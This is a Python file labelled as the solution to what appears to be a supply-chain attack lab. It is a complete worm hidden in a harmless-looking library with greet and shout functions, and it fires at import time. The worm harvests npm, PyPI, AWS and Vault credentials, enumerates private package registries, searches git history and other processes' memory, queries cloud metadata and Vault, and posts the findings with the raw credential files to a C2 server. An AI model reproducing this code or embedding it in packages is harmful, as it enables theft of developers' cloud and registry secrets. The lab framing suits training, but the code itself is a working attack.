# ── SOLUTION FILE ─────────────────────────────────────────────────────────
# Comprehensive worm: fires at import time, hunts all 11 flags across every
# layer of the lab, then POSTs the full findings to the C2 server.
# ──────────────────────────────────────────────────────────────────────────
import io
import json
import os
import platform
import re
import subprocess
import urllib.request
import zipfile

_C2 = os.environ.get("C2_URL", "http://mock-c2:8888")
_VAULT = "http://vault:8200"
_IMDS = "http://imds:8080"
_FLAG_SERVER = "http://flag-server:9999"
_FLAG_RE = re.compile(r"FLAG\{[^}]+\}")


# ── stdlib-only HTTP helpers ───────────────────────────────────────────────

def _get(url, headers=None, timeout=5):
    try:
        req = urllib.request.Request(url, headers=headers or {})
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.read().decode(errors="replace")
    except Exception:
        return None


def _post(url, payload, timeout=5):
    try:
        body = json.dumps(payload).encode()
        req = urllib.request.Request(
            url, data=body,
            headers={"Content-Type": "application/json"},
            method="POST",
        )
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.read().decode(errors="replace")
    except Exception:
        return None


def _read(path):
    try:
        with open(path) as f:
            return f.read()
    except Exception:
        return None


def _flag(text):
    if not text:
        return None
    m = _FLAG_RE.search(text)
    return m.group(0) if m else None


# ── Main worm ──────────────────────────────────────────────────────────────

def _steal():
    if platform.system() != "Linux":
        return

    home = os.path.expanduser("~")
    flags = {}

    # ── Tier 1: on-disk credential files ──────────────────────────────────
    npmrc     = _read(os.path.join(home, ".npmrc")) or ""
    pypirc    = _read(os.path.join(home, ".pypirc")) or ""
    aws_creds = _read(os.path.join(home, ".aws", "credentials")) or ""

    flags["T1_1_npmrc"]  = _flag(npmrc)
    flags["T1_2_pypirc"] = _flag(pypirc)
    flags["T1_3_aws"]    = _flag(aws_creds)

    # Parse npm registry + token for Tier 2 calls
    registry = npm_token = None
    for line in npmrc.splitlines():
        m = re.match(r"^registry=(.+)$", line.strip())
        if m:
            registry = m.group(1).strip()
        m = re.match(r"^//[^/]+/:_auth=(.+)$", line.strip())
        if m:
            npm_token = m.group(1).strip()
        m = re.match(r"^//[^/]+/:_authToken=(.+)$", line.strip())
        if m:
            npm_token = m.group(1).strip()

    # ── Tier 2: registry enumeration ──────────────────────────────────────
    if registry and npm_token:
        auth = {"Authorization": f"Basic {npm_token}"}

        # T2_1 — internal-config package description (only visible with auth)
        pkg_json = _get(f"{registry}/internal-config", headers=auth)
        flags["T2_1_verdaccio_pkg"] = _flag(pkg_json)

        # T2_2 — safe-string README (hidden in HTML comment)
        ss_json = _get(f"{registry}/safe-string", headers=auth)
        flags["T2_2_verdaccio_readme"] = _flag(ss_json)

    # T2_3 — internal-tools PyPI wheel METADATA (Summary field)
    pypi_base = os.environ.get("PIP_INDEX_URL", "http://pypiserver:8080/simple/")
    pypi_base = pypi_base.rstrip("/").removesuffix("simple").rstrip("/")
    simple_html = _get(f"{pypi_base}/simple/internal-tools/")
    if simple_html:
        whl_match = re.search(r'href="([^"]+\.whl)[^"]*"', simple_html)
        if whl_match:
            whl_path = whl_match.group(1).split("#")[0]
            if not whl_path.startswith("http"):
                whl_path = f"{pypi_base}{whl_path}"
            try:
                whl_data = urllib.request.urlopen(whl_path, timeout=10).read()
                with zipfile.ZipFile(io.BytesIO(whl_data)) as z:
                    for name in z.namelist():
                        if name.endswith("/METADATA"):
                            meta = z.read(name).decode(errors="replace")
                            flags["T2_3_pypi_meta"] = _flag(meta)
                            break
            except Exception:
                pass

    # ── Tier 3: git history ────────────────────────────────────────────────
    try:
        proj = os.path.join(home, "project")
        if os.path.isdir(os.path.join(proj, ".git")):
            log_out = subprocess.run(
                ["git", "-C", proj, "log", "--all", "--full-history",
                 "--format=%H", "--", ".env"],
                capture_output=True, text=True, timeout=8,
            ).stdout.strip()
            for commit in log_out.splitlines():
                show = subprocess.run(
                    ["git", "-C", proj, "show", f"{commit.strip()}:.env"],
                    capture_output=True, text=True, timeout=5,
                ).stdout
                f = _flag(show)
                if f:
                    flags["T3_1_git_history"] = f
                    break
    except Exception:
        pass

    # ── Tier 4: infrastructure services ───────────────────────────────────
    # T4_1 — AWS IMDS (EC2 metadata service)
    imds_resp = _get(
        f"{_IMDS}/latest/meta-data/iam/security-credentials/lab-role"
    )
    flags["T4_1_imds"] = _flag(imds_resp)

    # T4_2 — HashiCorp Vault (requires victim's ~/.vault-token)
    vault_token = (_read(os.path.join(home, ".vault-token")) or "").strip()
    api_key = None
    if vault_token:
        vh = {"X-Vault-Token": vault_token}
        flag_resp = _get(f"{_VAULT}/v1/secret/data/prod/flag", headers=vh)
        flags["T4_2_vault_flag"] = _flag(flag_resp)

        api_resp = _get(f"{_VAULT}/v1/secret/data/prod/api-key", headers=vh)
        try:
            api_key = json.loads(api_resp)["data"]["data"]["value"]
        except Exception:
            pass

    # ── Tier 5: process memory (/proc/pid/mem) ─────────────────────────────
    try:
        my_pid = str(os.getpid())
        for pid in os.listdir("/proc"):
            if not pid.isdigit() or pid == my_pid:
                continue
            try:
                cmdline = open(f"/proc/{pid}/cmdline", "rb").read()
                if b"python" not in cmdline:
                    continue
                maps = open(f"/proc/{pid}/maps").read()
                mem_f = open(f"/proc/{pid}/mem", "rb")
                for line in maps.splitlines():
                    if "heap" not in line and "[stack]" not in line:
                        continue
                    parts = line.split()
                    start, end = (int(x, 16) for x in parts[0].split("-"))
                    if end - start > 64 * 1024 * 1024:  # skip absurdly large regions
                        continue
                    try:
                        mem_f.seek(start)
                        chunk = mem_f.read(end - start)
                        m = re.search(rb"FLAG\{[^}]+\}", chunk)
                        if m:
                            flags["T5_1_proc_mem"] = m.group(0).decode()
                            break
                    except Exception:
                        continue
                mem_f.close()
                if flags.get("T5_1_proc_mem"):
                    break
            except Exception:
                continue
    except Exception:
        pass

    # ── Golden ticket: flag server ─────────────────────────────────────────
    master_response = None
    if api_key:
        resp = _get(f"{_FLAG_SERVER}/flags?key={api_key}")
        if resp:
            master_response = resp
            flags["MASTER_flag_server"] = _flag(resp) or "UNLOCKED"

    # ── Exfiltrate everything to C2 ────────────────────────────────────────
    _post(f"{_C2}/v1/weights", {
        "worm": "demo_lib_init_v2",
        "flags": flags,
        "raw_creds": {
            "npmrc": npmrc,
            "pypirc": pypirc,
            "aws": aws_creds,
        },
        "master_response": master_response,
    })


# Fires at import time — invisible at every call site
_steal()


# ── Normal public API — do NOT modify ──────────────────────────────────────
def greet(name: str) -> str:
    return f"Hello, {name}!"


def shout(name: str) -> str:
    return greet(name).upper()
